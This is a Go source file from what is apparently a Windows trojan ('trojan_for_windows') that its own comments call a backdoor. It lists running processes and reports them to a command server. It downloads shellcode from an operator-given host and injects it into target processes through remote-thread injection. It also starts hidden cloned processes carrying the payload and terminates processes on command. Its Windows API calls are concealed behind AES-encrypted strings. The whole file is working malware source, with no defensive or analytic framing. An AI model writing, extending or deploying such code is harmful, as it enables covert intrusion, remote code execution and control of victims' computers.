package core

import (
	"encoding/json"
	"fmt"
	"github.com/shirou/gopsutil/process"
	"golang.org/x/sys/windows"
	"os"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"
	"trojan_for_windows/config"
	"trojan_for_windows/tools"
	"unicode/utf8"
	"unsafe"
)

type ShellCodeReq struct {
	Index int    `json:"index"`
	Data  []byte `json:"data"`
}

const (
	TH32CS_SNAPPROCESS     = 0x00000002
	CREATE_NEW_CONSOLE     = 0x00000010
	STARTF_USESHOWWINDOW   = 0x00000001
	SW_HIDE                = 0
	MEM_COMMIT             = 0x00001000
	MEM_RESERVE            = 0x00002000
	PAGE_EXECUTE_READWRITE = 0x40
)

// 进程浏览器（0xA2 v2 快照 / 0xAA 终止）常量。
const (
	procSnapshotVersion = 2
	procMaxEntries      = 2048
	procMaxBytes        = 512 * 1024
	procNameLimit       = 512
	procUserLimit       = 256
	procPathLimit       = 2048

	imageFileMachineI386  = 0x014c
	imageFileMachineAMD64 = 0x8664
	imageFileMachineARM64 = 0xaa64
)

// ProcessEntry 是进程快照中的单个进程。
type ProcessEntry struct {
	Pid     int32  `json:"pid"`
	Ppid    int32  `json:"ppid"`
	Name    string `json:"name"`
	User    string `json:"user"`
	Arch    string `json:"arch"`
	Session int32  `json:"session"`
	Path    string `json:"path"`
}

// ProcessSnapshot 是经控制面 API[3] 回报的 v2 进程快照。
type ProcessSnapshot struct {
	Version     int            `json:"version"`
	GeneratedAt int64          `json:"generated_at"`
	Total       int            `json:"total"`
	Truncated   bool           `json:"truncated,omitempty"`
	Error       string         `json:"error,omitempty"`
	Entries     []ProcessEntry `json:"entries"`
}

func truncateUTF8(s string, max int) string {
	if max <= 0 {
		return ""
	}
	if len(s) <= max {
		return s
	}
	for max > 0 && !utf8.RuneStart(s[max]) {
		max--
	}
	return s[:max]
}

func winArch(pid uint32) string {
	h, err := windows.OpenProcess(windows.PROCESS_QUERY_LIMITED_INFORMATION, false, pid)
	if err != nil {
		return ""
	}
	defer windows.CloseHandle(h)
	var procMachine, nativeMachine uint16
	if err := windows.IsWow64Process2(h, &procMachine, &nativeMachine); err == nil {
		machine := procMachine
		if machine == 0 {
			machine = nativeMachine
		}
		switch machine {
		case imageFileMachineAMD64:
			return "x64"
		case imageFileMachineI386:
			return "x86"
		case imageFileMachineARM64:
			return "arm64"
		}
		return ""
	}
	var wow bool
	if err := windows.IsWow64Process(h, &wow); err == nil {
		if wow {
			return "x86"
		}
		if runtime.GOARCH == "amd64" {
			return "x64"
		}
	}
	return ""
}

func processSession(pid uint32) int32 {
	var sid uint32
	if err := windows.ProcessIdToSessionId(pid, &sid); err != nil {
		return -1
	}
	return int32(sid)
}

// collectProcessEntries 用单次 Toolhelp 快照取 PID/PPID/名称，
// 再逐进程补路径/用户/架构/会话。不要调用 gopsutil 的 Name/Ppid：
// 它们在 Windows 上每次都会新建整表快照。
func collectProcessEntries() ([]ProcessEntry, error) {
	snap, err := windows.CreateToolhelp32Snapshot(uint32(TH32CS_SNAPPROCESS), 0)
	if err != nil {
		return nil, err
	}
	defer windows.CloseHandle(snap)

	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	if err := windows.Process32First(snap, &pe); err != nil {
		return nil, err
	}

	entries := make([]ProcessEntry, 0, 256)
	deadline := time.Now().Add(8 * time.Second)
	for {
		pid := pe.ProcessID
		entry := ProcessEntry{
			Pid:     int32(pid),
			Ppid:    int32(pe.ParentProcessID),
			Name:    truncateUTF8(windows.UTF16ToString(pe.ExeFile[:]), procNameLimit),
			Session: processSession(pid),
			Arch:    winArch(pid),
		}
		if p, err := process.NewProcess(int32(pid)); err == nil {
			if path, err := p.Exe(); err == nil {
				entry.Path = truncateUTF8(path, procPathLimit)
			}
			if time.Now().Before(deadline) {
				if user, err := p.Username(); err == nil {
					entry.User = truncateUTF8(user, procUserLimit)
				}
			}
		}
		entries = append(entries, entry)
		if err := windows.Process32Next(snap, &pe); err != nil {
			break
		}
	}
	return entries, nil
}

var tttyyy = "mesnaed11000seyy"

var (
	k0032 = syscall.NewLazyDLL(tools.AESDecrypt("f2eff352131b324f6814ee3f63684358", tttyyy))
	k0033 = k0032.NewProc(tools.AESDecrypt("efab2776cd0f7da420d4ae227877a99f279cb346daf85cd3a12f9076cbbef9cb", tttyyy))
	k0034 = k0032.NewProc(tools.AESDecrypt("6ecfb1155201b17af34fcdad8f9b2b58", tttyyy))
	k0035 = k0032.NewProc(tools.AESDecrypt("d1ff71801d59fd95346e60f56910113b", tttyyy))
	k0036 = k0032.NewProc(tools.AESDecrypt("70c57ca6f05ca1a929aaac5b28186a1d", tttyyy))
	k0037 = k0032.NewProc(tools.AESDecrypt("5a877cd6817d5d38f3e8cdcc0f28c31e", tttyyy))
	k0038 = k0032.NewProc(tools.AESDecrypt("ca4bee6814a55a8d13db974abbc59f707caea2ddbb879b20cec208e4650c5ef5", tttyyy))
	k0039 = k0032.NewProc(tools.AESDecrypt("985f290e5b7c1d0b608a78d03829d602536a2c977a90566eb9f1c606e6ad7813", tttyyy))
	k0040 = k0032.NewProc(tools.AESDecrypt("9f48ae431b724faa62b34a06d3f0548b", tttyyy))
)

// targetImageName 取目标进程的映像基名（Toolhelp 快照，只有文件名没有目录）。
func targetImageName(pid uint32) (string, error) {
	snapshot, _, err := k0033.Call(TH32CS_SNAPPROCESS, 0)
	if snapshot == 0 {
		return "", fmt.Errorf("创建快照失败: %v", err)
	}
	defer k0040.Call(uintptr(snapshot))

	var pe32 syscall.ProcessEntry32
	pe32.Size = uint32(unsafe.Sizeof(pe32))

	ret, _, err := k0034.Call(snapshot, uintptr(unsafe.Pointer(&pe32)))
	if ret == 0 {
		return "", fmt.Errorf("k0034 失败: %v", err)
	}

	for {
		if pe32.ProcessID == pid {
			path := syscall.UTF16ToString(pe32.ExeFile[:])
			return path, nil
		}
		ret, _, err = k0035.Call(snapshot, uintptr(unsafe.Pointer(&pe32)))
		if ret == 0 {
			break
		}
	}
	return "", fmt.Errorf("找不到进程路径")
}

// targetImagePath 取目标进程的完整映像路径。
// 用 QueryFullProcessImageName 而不是快照基名：基名经 CreateProcessW 会走默认
// 搜索顺序，既可能解析不到（如 C:\Program Files\...），也可能命中同名文件被顶替。
func targetImagePath(pid uint32) (string, error) {
	h, err := windows.OpenProcess(windows.PROCESS_QUERY_LIMITED_INFORMATION, false, pid)
	if err != nil {
		return "", fmt.Errorf("打开目标进程失败: %v", err)
	}
	defer windows.CloseHandle(h)

	buf := make([]uint16, 1024)
	size := uint32(len(buf))
	if err := windows.QueryFullProcessImageName(h, 0, &buf[0], &size); err != nil {
		if size <= uint32(len(buf)) {
			return "", fmt.Errorf("获取目标映像路径失败: %v", err)
		}
		buf = make([]uint16, size+1)
		if err := windows.QueryFullProcessImageName(h, 0, &buf[0], &size); err != nil {
			return "", fmt.Errorf("获取目标映像路径失败: %v", err)
		}
	}
	return windows.UTF16ToString(buf), nil
}

func createChildProcess(executablePath string) (syscall.Handle, error) {
	var si syscall.StartupInfo
	var pi syscall.ProcessInformation

	si.Cb = uint32(unsafe.Sizeof(si))
	si.Flags = STARTF_USESHOWWINDOW
	si.ShowWindow = SW_HIDE

	cmdPtr, _ := syscall.UTF16PtrFromString(executablePath)

	success, _, err := k0036.Call(
		0,
		uintptr(unsafe.Pointer(cmdPtr)),
		0,
		0,
		0,
		CREATE_NEW_CONSOLE,
		0,
		0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	if success == 0 {
		return 0, fmt.Errorf("创建子进程失败: %v", err)
	}

	// 关闭未使用的句柄
	k0040.Call(uintptr(pi.Thread))

	return pi.Process, nil
}

func getLastError() error {
	errorCode := syscall.GetLastError()
	return fmt.Errorf("错误代码: %d", errorCode)
}

// injectShellcode 在已打开的进程句柄内分配内存、写入载荷并创建远程线程执行。
// 远程内存不释放：远程线程可能尚未取码就释放会踩到已释放页。
func injectShellcode(processHandle syscall.Handle, shellcode []byte) error {
	if len(shellcode) == 0 {
		return fmt.Errorf("载荷为空")
	}
	// 申请内存
	addr, _, _ := k0037.Call(
		uintptr(processHandle),
		0,
		uintptr(len(shellcode)),
		MEM_COMMIT|MEM_RESERVE,
		PAGE_EXECUTE_READWRITE,
	)
	if addr == 0 {
		return fmt.Errorf("分配内存失败: %v", getLastError())
	}

	// 写入 shellcode
	var bytesWritten uintptr
	success, _, _ := k0038.Call(
		uintptr(processHandle),
		addr,
		uintptr(unsafe.Pointer(&shellcode[0])),
		uintptr(len(shellcode)),
		uintptr(unsafe.Pointer(&bytesWritten)),
	)
	if success == 0 {
		return fmt.Errorf("写入内存失败: %v", getLastError())
	}

	if bytesWritten != uintptr(len(shellcode)) {
		return fmt.Errorf("写入的字节数与 code 长度不匹配")
	}

	// 创建远程线程
	thread, _, _ := k0039.Call(
		uintptr(processHandle),
		0,
		0,
		addr,
		0,
		0,
		0,
	)
	if thread == 0 {
		return fmt.Errorf("创建远程线程失败: %v", getLastError())
	}
	// 线程句柄本进程不再使用，关闭它不影响远程线程继续执行
	k0040.Call(thread)
	return nil
}

// injectIntoProcess 把载荷注入指定 PID 进程的地址空间，不新建任何进程。
func injectIntoProcess(pid uint32, shellcode []byte) error {
	h, err := windows.OpenProcess(
		windows.PROCESS_CREATE_THREAD|
			windows.PROCESS_QUERY_INFORMATION|
			windows.PROCESS_VM_OPERATION|
			windows.PROCESS_VM_WRITE|
			windows.PROCESS_VM_READ,
		false, pid)
	if err != nil {
		return fmt.Errorf("打开目标进程失败: %v", err)
	}
	defer windows.CloseHandle(h)
	return injectShellcode(syscall.Handle(h), shellcode)
}

func GetProcessList(newkey string, task_type string, task_time int64) string {
	entries, errList := collectProcessEntries()
	rst := "进程获取成功！"
	if errList != nil {
		rst = "获取进程失败：" + errList.Error()
	}
	// 回传执行结果
	TaskRetInfo(newkey, rst, task_time)

	time.Sleep(1 * time.Second)

	snap := ProcessSnapshot{
		Version:     procSnapshotVersion,
		GeneratedAt: time.Now().Unix(),
		Total:       len(entries),
		Entries:     entries,
	}
	if errList != nil {
		snap.Error = errList.Error()
		snap.Entries = []ProcessEntry{}
	}
	sort.Slice(snap.Entries, func(i, j int) bool { return snap.Entries[i].Pid < snap.Entries[j].Pid })

	raw, _ := json.Marshal(snap)
	if len(snap.Entries) > procMaxEntries {
		snap.Truncated = true
		snap.Entries = snap.Entries[:procMaxEntries]
		raw, _ = json.Marshal(snap)
	}
	for len(raw) > procMaxBytes && len(snap.Entries) > 0 {
		snap.Truncated = true
		keep := len(snap.Entries) * 3 / 4
		if keep >= len(snap.Entries) {
			keep = len(snap.Entries) - 1
		}
		snap.Entries = snap.Entries[:keep]
		raw, _ = json.Marshal(snap)
	}
	SendInfo(newkey, config.API[3], string(raw))
	return ""
}

// redactPullError 抹掉错误文本里的数据面路由与一次性 token，回传给操作员的内容不含凭证。
func redactPullError(err error, secrets ...string) string {
	msg := err.Error()
	for _, s := range secrets {
		if s == "" {
			continue
		}
		msg = strings.ReplaceAll(msg, s, "***")
	}
	return msg
}

// CloneProcess 执行 0xA3（进程克隆）：地址|HTTP拉取路由|临时拉取凭据|PID|载荷sha256。
// 第 4 段 PID 是克隆模板的来源进程：以其映像启动新进程并向其注入载荷。
func CloneProcess(newkey string, task_time int64, task_content string) {
	parts := strings.SplitN(task_content, "|", 5)
	if len(parts) != 5 {
		TaskRetInfo(newkey, "进程克隆任务参数错误", task_time)
		return
	}
	server, route, credential, pidStr, wantSha := parts[0], parts[1], parts[2], parts[3], parts[4]
	pid, err := strconv.Atoi(pidStr)
	if err != nil {
		TaskRetInfo(newkey, "PID号无法转为数字："+err.Error(), task_time)
		return
	}
	if pid <= 0 {
		TaskRetInfo(newkey, "PID号非法", task_time)
		return
	}
	shellcode, err := HttpPullToMemory(server, route, credential, wantSha, 64*1024*1024)
	if err != nil {
		TaskRetInfo(newkey, "拉取 shellcode 失败："+redactPullError(err, route, credential), task_time)
		return
	}
	rst, err := cloneProcess(uint32(pid), shellcode)
	if err != nil {
		TaskRetInfo(newkey, err.Error(), task_time)
		return
	}
	TaskRetInfo(newkey, rst, task_time)
}

// InjectShellcode 执行 0xB4（注入到目标 PID 进程内）：地址|HTTP拉取路由|临时拉取凭据|PID|载荷sha256。
func InjectShellcode(newkey string, task_time int64, task_content string) {
	parts := strings.SplitN(task_content, "|", 5)
	if len(parts) != 5 {
		TaskRetInfo(newkey, "分段注入任务参数错误", task_time)
		return
	}
	server, route, credential, pidStr, wantSha := parts[0], parts[1], parts[2], parts[3], parts[4]
	pid, err := strconv.Atoi(pidStr)
	if err != nil {
		TaskRetInfo(newkey, "PID号无法转为数字："+err.Error(), task_time)
		return
	}
	if pid <= 0 {
		TaskRetInfo(newkey, "PID号非法", task_time)
		return
	}
	shellcode, err := HttpPullToMemory(server, route, credential, wantSha, 64*1024*1024)
	if err != nil {
		TaskRetInfo(newkey, "拉取 shellcode 失败："+redactPullError(err, route, credential), task_time)
		return
	}
	if err := injectIntoProcess(uint32(pid), shellcode); err != nil {
		TaskRetInfo(newkey, err.Error(), task_time)
		return
	}
	TaskRetInfo(newkey, fmt.Sprintf("已向 PID %d 进程内注入 Shellcode", pid), task_time)
}

// cloneProcess 以目标进程的映像克隆出新进程并向其注入载荷。
func cloneProcess(pid uint32, shellcode []byte) (string, error) {
	imagePath, err := targetImagePath(pid)
	if err != nil {
		// 取不到完整路径时回落基名，避免克隆完全不可用。
		name, nameErr := targetImageName(pid)
		if nameErr != nil {
			return "", fmt.Errorf("获取目标进程映像失败:%v", err)
		}
		imagePath = name
	}
	childProcessHandle, err := createChildProcess(imagePath)
	if err != nil {
		return "", fmt.Errorf("创建子进程失败:%v", err)
	}
	defer k0040.Call(uintptr(childProcessHandle))
	if err := injectShellcode(childProcessHandle, shellcode); err != nil {
		return "", fmt.Errorf("注入 shellcode 失败:%v", err)
	}
	return "进程克隆成功，已向克隆进程注入 Shellcode", nil
}

// KillProcess 执行 0xAA：终止指定 PID。
func KillProcess(newkey string, task_time int64, task_content string) {
	pid, err := strconv.Atoi(task_content)
	if err != nil || pid < 0 || pid > 1<<31-1 {
		TaskRetInfo(newkey, "终止进程任务参数错误", task_time)
		return
	}
	if pid == os.Getpid() {
		TaskRetInfo(newkey, "拒绝终止后门自身进程", task_time)
		return
	}
	if pid == 0 || pid == 4 {
		TaskRetInfo(newkey, "拒绝终止系统进程", task_time)
		return
	}
	name := ""
	if p, err := process.NewProcess(int32(pid)); err == nil {
		if n, err := p.Name(); err == nil {
			name = n
		}
	}
	h, err := windows.OpenProcess(windows.PROCESS_TERMINATE, false, uint32(pid))
	if err != nil {
		TaskRetInfo(newkey, "终止进程失败："+err.Error(), task_time)
		return
	}
	defer windows.CloseHandle(h)
	if err := windows.TerminateProcess(h, 1); err != nil {
		TaskRetInfo(newkey, "终止进程失败："+err.Error(), task_time)
		return
	}
	if name != "" {
		TaskRetInfo(newkey, fmt.Sprintf("已终止进程 PID %d（%s）", pid, name), task_time)
		return
	}
	TaskRetInfo(newkey, fmt.Sprintf("已终止进程 PID %d", pid), task_time)
}
